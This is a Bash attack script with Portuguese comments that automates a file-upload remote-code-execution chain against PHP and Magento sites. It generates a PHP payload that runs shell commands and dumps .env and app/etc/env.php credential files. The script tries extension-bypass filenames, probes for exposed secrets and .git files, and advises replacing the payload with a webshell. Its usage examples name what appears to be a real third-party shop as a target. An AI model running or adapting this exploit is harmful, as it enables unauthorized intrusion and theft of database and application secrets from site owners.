#!/usr/bin/env bash
# ============================================================================
# 18-lab-upload-rce.sh
# Cadeia: upload -> gravacao -> URL conhecida -> execucao -> leitura de config
# Modo padrao: alvo REMOTO autorizado. Use --local para o lab php -S.
# ============================================================================
set -u
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
source "$ROOT/lib/common.sh"
start_log "18-lab-upload-rce"

MODO="remoto"
TARGET=""
UPLOAD_PATH="/"
CAMPO="testimonial_img"
EXEC_BASE=""
COOKIE=""
BASIC=""
INSECURE=0

uso() {
cat <<'TXT'
Uso:
  ./scripts/18-lab-upload-rce.sh https://alvo.exemplo.com --upload /caminho/endpoint [opcoes]

Obrigatorio no modo remoto:
  URL                    alvo autorizado (sem barra no fim)

Opcoes:
  --upload CAMINHO       endpoint que recebe o arquivo        (padrao: /)
  --campo NOME           nome do campo do formulario         (padrao: testimonial_img)
  --exec-base CAMINHO    pasta publica onde o arquivo cai    (ex: /media/upload)
  --cookie "a=b"|arq     sessao: string de cookie ou arquivo netscape
  --basic usuario:senha  HTTP Basic auth
  -k, --inseguro         ignorar erro de certificado
  --local                roda o lab local (php -S) em vez do alvo
  -h, --help             esta ajuda

Exemplos:
  # lab seu, com PHP real
  ./scripts/18-lab-upload-rce.sh https://lab.seudominio.com \
      --upload /lab-upload/index.php --exec-base /lab-upload/uploads

  # Magento com sessao de admin salva em cookies.txt
  ./scripts/18-lab-upload-rce.sh https://www.distribuidoramegamix.com.br \
      --upload /admin/media/upload --campo image --cookie cookies.txt --exec-base /media/upload

  # ensaio local
  ./scripts/18-lab-upload-rce.sh --local
TXT
}

while [ $# -gt 0 ]; do
  case "$1" in
    --local)       MODO="local"; shift ;;
    --upload)      UPLOAD_PATH="${2:-}"; shift 2 ;;
    --campo)       CAMPO="${2:-}"; shift 2 ;;
    --exec-base)   EXEC_BASE="${2:-}"; shift 2 ;;
    --cookie)      COOKIE="${2:-}"; shift 2 ;;
    --basic)       BASIC="${2:-}"; shift 2 ;;
    -k|--inseguro) INSECURE=1; shift ;;
    -h|--help)     uso; finish_log; exit 0 ;;
    -*)            echo "Opcao desconhecida: $1"; uso; finish_log; exit 1 ;;
    *)             if [ -z "$TARGET" ]; then TARGET="$1"; shift
                   else echo "Argumento extra: $1"; finish_log; exit 1; fi ;;
  esac
done

OPTS=(-sS --max-time 25)
[ "$INSECURE" = 1 ] && OPTS+=(-k)
[ -n "$COOKIE" ]    && OPTS+=(-b "$COOKIE")
[ -n "$BASIC" ]     && OPTS+=(-u "$BASIC")

PAYLOAD_DIR="$(mktemp -d)"
LAB_PID=""
trap 'rm -rf "$PAYLOAD_DIR"; [ -n "$LAB_PID" ] && kill "$LAB_PID" 2>/dev/null; true' EXIT

# ---------------------------------------------------------------------------
# payload: prova execucao + tenta ler config em varios niveis acima
# ---------------------------------------------------------------------------
criar_payload() {
  local saida="$PAYLOAD_DIR/$1"
  {
    echo '<?php'
    echo 'header("Content-Type: text/plain");'
    echo 'echo "RCE_OK\n";'
    echo '$u = @shell_exec("id 2>&1");'
    echo 'echo "UID: "; echo $u ? $u : "shell_exec desabilitado\n";'
    echo 'echo "DIR: ".getcwd()."\n";'
    echo 'foreach (["/../.env","/.env","/../.env.fake","/../../.env","/../../../.env",'
    echo '          "/../../../../.env","/../../app/etc/env.php","/../../../app/etc/env.php"] as $p) {'
    echo '  $f = @realpath(__DIR__.$p);'
    echo '  if ($f && @is_readable($f)) { echo "-- ".$f." --\n".@file_get_contents($f)."\n"; }'
    echo '}'
    echo 'echo "PHP: ".PHP_VERSION."\n";'
    echo '?>'
  } > "$saida"
}

CANDIDATOS=(
  "teste.php|text/plain"
  "teste.phtml|text/plain"
  "teste.php5|text/plain"
  "teste.pht|text/plain"
  "teste.php.jpg|image/jpeg"
  "teste.php.png|image/png"
  "teste.php|application/x-php"
)

# ---------------------------------------------------------------------------
probe_arquivos() {
  local lista=(/.env /.env.bak /.env.local /.git/HEAD /app/etc/env.php /composer.json /package.json)
  local p code size
  echo
  echo "== Leitura direta de arquivos sensiveis =="
  for p in "${lista[@]}"; do
    code=$(curl "${OPTS[@]}" -o "$PAYLOAD_DIR/cfg.body" -w '%{http_code}' "$TARGET$p" 2>/dev/null) || code="000"
    size=$(stat -c%s "$PAYLOAD_DIR/cfg.body" 2>/dev/null || echo 0)
    if [ "$code" = "200" ] && [ "$size" -gt 0 ]; then
      printf '   [200] %s (%s bytes)\n' "$p" "$size"
    elif [ "$code" = "200" ]; then
      printf '   [200] %s (vazio: PHP executou mas nao imprime nada)\n' "$p"
    elif [ "$code" = "403" ]; then
      printf '   [403] %s (existe, bloqueado por regra)\n' "$p"
    else
      printf '   [%s] %s\n' "$code" "$p"
    fi
  done
}

do_remoto() {
  [ -n "$TARGET" ] || { echo "Faltou a URL do alvo. Veja --help."; finish_log; exit 1; }
  TARGET="${TARGET%/}"
  local alvo="$TARGET$UPLOAD_PATH"
  local resp="$PAYLOAD_DIR/resp.body"
  local ok=() par nome mime code

  echo "== Upload remoto =="
  echo "   endpoint: $alvo"
  echo "   campo:    $CAMPO"
  echo

  for par in "${CANDIDATOS[@]}"; do
    nome="${par%%|*}"; mime="${par##*|}"
    criar_payload "$nome"
    code=$(curl "${OPTS[@]}" -o "$resp" -w '%{http_code}' \
             -F "$CAMPO=@$PAYLOAD_DIR/$nome;type=$mime" \
             -F "enviar=1" "$alvo" 2>/dev/null) || code="000"
    printf '   %-16s %-18s http=%s bytes=%s\n' \
      "$nome" "$mime" "$code" "$(stat -c%s "$resp" 2>/dev/null || echo 0)"
    case "$code" in 200|201|202|302|303|307) ok+=("$nome") ;; esac
  done
  echo

  probe_arquivos

  echo
  echo "== Procurando execucao =="
  local urls=() u pcode corpo="$PAYLOAD_DIR/probe.body" achou=0 fonte=0
  if [ "${#ok[@]}" -gt 0 ]; then
    for nome in "${ok[@]}"; do
      [ -n "$EXEC_BASE" ] && urls+=("$TARGET$EXEC_BASE/$nome")
      urls+=("$TARGET/uploads/$nome" "$TARGET/$nome")
    done
  else
    echo "   nenhum upload aceito (2xx/3xx). Revise --upload, --campo, --cookie."
  fi

  for u in $(printf '%s\n' "${urls[@]:-}" | awk 'NF && !seen[$0]++'); do
    pcode=$(curl "${OPTS[@]}" -o "$corpo" -w '%{http_code}' "$u" 2>/dev/null) || pcode="000"
    if grep -q "RCE_OK" "$corpo" 2>/dev/null; then
      echo "   [EXECUTOU] $u"
      sed 's/^/      /' "$corpo" | head -n 40
      achou=1
    elif grep -q "<?php" "$corpo" 2>/dev/null; then
      echo "   [FONTE CRUA] $u (http=$pcode) -> entregou o .php sem executar"
      fonte=1
    else
      echo "   [x] $u (http=$pcode, $(stat -c%s "$corpo" 2>/dev/null || echo 0) bytes)"
    fi
  done

  echo
  if [ "$achou" = 1 ]; then
    echo "Leitura: upload + gravacao + URL conhecida + execucao. Cadeia completa no alvo."
    echo "Proximo passo: com execucao, trocar o payload por webshell minima e ler app/etc/env.php."
  elif [ "$fonte" = 1 ]; then
    echo "Leitura: upload e gravacao OK, mas o servidor entrega .php como texto."
    echo "Motivos tipicos: front estatico (Cloudflare Pages/S3), proxy sem fastcgi,"
    echo "ou pasta de media com engine PHP desligada. Caminho util: achar endpoint no backend"
    echo "que grave fora de pasta estatica, ou subir .htaccess junto (AllowOverride ligado)."
  else
    echo "Leitura: nada provado. Confirme o endpoint/campo com a aba Network do navegador"
    echo "logado (--cookie) e o caminho publico real do diretorio de upload (--exec-base)."
  fi
}

do_local() {
  command -v php >/dev/null || { echo "PHP nao encontrado. Rode php -v"; finish_log; exit 1; }
  cd "$ROOT/lab-upload" || { echo "lab-upload ausente"; finish_log; exit 1; }
  rm -f uploads/*.php uploads/*.phtml 2>/dev/null
  criar_payload "teste-local.php"
  php -S 127.0.0.1:8080 >/tmp/lab-upload-rce.log 2>&1 &
  LAB_PID=$!
  sleep 1
  echo "== Upload no lab local =="
  curl -s -o /dev/null -w '   http=%{http_code}\n' \
    -F "testimonial_img=@$PAYLOAD_DIR/teste-local.php;type=text/plain" http://127.0.0.1:8080/
  echo "== Arquivo gravado =="
  ls -l uploads/teste-local.php 2>/dev/null || echo "   nao gravado"
  echo "== Execucao =="
  curl -s http://127.0.0.1:8080/uploads/teste-local.php
  echo
  echo "Leitura: cadeia completa no lab local. Depois repita sem --local apontando para o alvo."
}

if [ "$MODO" = "local" ]; then do_local; else do_remoto; fi
finish_log